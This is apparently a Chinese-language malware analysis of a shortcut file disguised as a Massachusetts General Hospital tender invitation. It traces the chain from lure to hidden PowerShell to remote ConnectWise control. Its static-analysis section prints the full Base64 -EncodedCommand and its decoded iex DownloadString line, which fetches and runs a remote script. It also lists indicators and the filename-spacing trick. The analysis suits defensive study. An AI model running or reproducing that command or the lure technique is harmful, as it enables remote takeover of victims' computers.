# [sample] Windows 2026-11 假冒麻省总医院招标邀请 `.lnk` 快捷方式借 `-EncodedCommand` 无文件投递 ConnectWise 远控实样

* **攻击类型**：高危权限诱导 · 商业远程监控与管理（RMM）工具滥用（医院招标诱饵 `.lnk` 快捷方式 + 无窗 PowerShell UTF-16LE Base64 `-EncodedCommand` 无文件拉取 + `ConnectWise` 远控部署）
* **活跃时间与地区**：2026-11-04（MalwareBazaar 捕获） · 针对医疗与政企招投标部门（冒充美国麻省总医院 Massachusetts General Hospital, MGH 招标邀请函） · 原文未披露具体发案数、感染量或涉案金额
* **涉事软件与样本**：原始快捷方式名 `RFP_Invitation_MGH-2026-1047 .lnk`（`2,655` 字节，注意扩展名前含伪装空格） · 目标执行程序 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` · 图标来源 `%SystemRoot%\System32\shell32.dll` · 远端载荷脚本 URL `hxxps://im-quirky[.]com/csr/payload[.]ps1` · 关联远控家族 `ConnectWise`（`ConnectWise ScreenConnect`） · 构建机元数据残留路径 `C:\Users\showb\AppData\Local\Temp`、主机/标识符 `chosen_savage`（SID `S-1-5-21-4032572112-3691435692-2365930158-1001`） · SHA-256 `d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365` · 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-HealthcareRFP-LNK_d08569427291_d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ConnectWise-HealthcareRFP-LNK_d08569427291a4ec.lnk`（归档副本：`corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（医疗招标邀请函压缩包投递）

* **行为序列与强迫交互**：
  1. 攻击者冒充知名医疗机构麻省总医院（MGH）向目标单位招投标或采购部门投递包含 `RFP_Invitation_MGH-2026-1047 .lnk`（2,655 字节）的招标邀请压缩包。
  2. 快捷方式通过带有年度与项目编号（`2026-1047`）的 RFP 招标文件命名及系统 `shell32.dll` 图标伪装，并在 `.lnk` 扩展名前插入空格字符干扰人工肉眼识别文件类型。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件正文或沟通对话具体话术。

![阶段 1 实景（同行为序列系统/机制真实参照）：以技术支持或招投标/公文核验协助为由引导受害者在 Windows 端配合操作的入口参照（画面实景：Windows Quick Assist 窗口标题 Get help，说明“Let someone you trust view your screen or take control of your PC”，含 Security code from assistant 标签、Enter code 输入框与灰色 Submit 按钮）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：双击触发无窗 PowerShell 无文件拉取远端脚本

* **行为序列与强迫交互**：
  1. 受害者误将 `RFP_Invitation_MGH-2026-1047 .lnk` 当作招标邀请文件双击打开。
  2. Windows Shell 依据 ShellLink 结构直接拉起 `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`，传入隐藏窗口与绕过执行策略参数 `-w hidden -ep bypass -EncodedCommand ...`。
  3. 编码后的命令在内存中无文件解码并执行 `iex(New-Object Net.WebClient).DownloadString('https://im-quirky[.]com/csr/payload.ps1')`，直接从外部域拉取并执行二阶段 PowerShell 载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：商业 RMM 安装与权限放行

* **行为序列与强迫交互**：
  1. `payload.ps1` 在受害者主机侧拉起预配置的合法 `ConnectWise`（ScreenConnect）远程控制安装程序（注：`.lnk` 字节边界止于调用 PowerShell 拉取 `payload.ps1`，`ConnectWise` 部署行为源于关联情报及家族标签归因）。
  2. 在商业 RMM 滥用攻击序列中，若预配置客户端携带厂商有效数字签名并在请求系统级服务注册时弹出 Windows UAC 蓝色确认框，受害者在“查阅/配合医院招标流程”心理预期下容易点击「Yes」放行驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（同行为序列系统/机制真实参照）：Windows 11 安全桌面 User Account Control (UAC) 合法签名发布者确认弹窗参照，蓝色标题栏询问「Do you want to allow this app to make changes to your device?」，显示 Verified publisher 及 Yes / No 按钮](../../assets/samples/windows/ref_official_win11_uac_signed_consent.png)

#### 阶段 4：持久控机与内部信息窃取

* **行为序列与强迫交互**：
  1. `ConnectWise` 客户端以服务形式驻留并向攻击者控制端报到，使其获得对医疗或政企终端的完整远程桌面、文件读写与后台命令执行控制权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（同行为序列商业 RMM 远程运维接管控制台机制参照，非 ConnectWise 专属面板）：SimpleHelp 远程支持技师控制台，左侧 Machines 设备树列出设备分组，中部显示会话详情与 Remote Support、Screen Sharing、File Transfer 等操作工具栏，底部为 CPU 55%、内存 89% 状态条](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **ShellLink（`.lnk`）实测二进制字段提取与 `-EncodedCommand` 完整解码**：

```text
TargetPath        : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
WorkingDirectory  : C:\Users\showb\AppData\Local\Temp
IconLocation      : %SystemRoot%\System32\shell32.dll
Machine/Tracker   : chosen_savage (SID: S-1-5-21-4032572112-3691435692-2365930158-1001)

Raw Arguments:
-w hidden -ep bypass -EncodedCommand aQBlAHgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwAHMAOgAvAC8AaQBtAC0AcQB1AGkAcgBrAHkALgBjAG8AbQAvAGMAcwByAC8AcABhAHkAbABvAGEAZAAuAHAAcwAxACcAKQA=

Decoded UTF-16LE Command:
iex(New-Object Net.WebClient).DownloadString('https://im-quirky.com/csr/payload.ps1')
```

* **对抗特征与静态分析边界**：
  1. **UTF-16LE Base64 隐藏明文 URL**：恶意下载 URL `im-quirky[.]com/csr/payload.ps1` 经 UTF-16LE Base64 编码藏于 `-EncodedCommand` 参数中，仅扫描明文 ASCII 字符串的简易提取器无法直接检出 URL，需先解析 ShellLink 参数区并按 UTF-16LE 解码。
  2. **文件名空格伪装与无窗无文件执行**：诱饵文件在 `.lnk` 前保留尾随空格（`RFP_Invitation_MGH-2026-1047 .lnk`）并绑定 `shell32.dll` 图标；执行期使用 `-w hidden -ep bypass` 配合 `iex(...)` 内存加载，不在磁盘落地二阶段 `.ps1` 脚本。
  3. **静态分析边界**：LNK 字节本体经解码后可 100% 实证“调用 PowerShell 无文件下载执行 `im-quirky[.]com/csr/payload.ps1`”；下游 `ConnectWise` RMM 归属源自 MalwareBazaar 家族标签及关联事件上下文。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部权威网页报告（本案基于 MalwareBazaar 实时捕获样本及站内关联事件档案 `[事件] 报税季假冒IRS税务文档预览页诱导点击下载运行预配置ScreenConnect远控` 整理；注：该事件页以 IRS 税务诱饵为主线，本样本诱饵为 MGH 医院招标邀请）
* **真实下载样本**：
  * 样本来源：`MalwareBazaar` 实时捕获样本（`2026-11-04`，家族标签 `ConnectWise`）
  * 完整 SHA-256：`d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365`
  * 本地 `样本总库_All_Samples` 路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/ConnectWise-HealthcareRFP-LNK_d08569427291_d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/ConnectWise-HealthcareRFP-LNK_d08569427291a4ec.lnk`
  * 归档副本路径：`corpus/samples/unpacked/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.lnk`、`corpus/samples/raw/d08569427291a4ec/d08569427291a4ec1842a5d04833365fe537f82ebe603d496444693fa25fd365.zip`
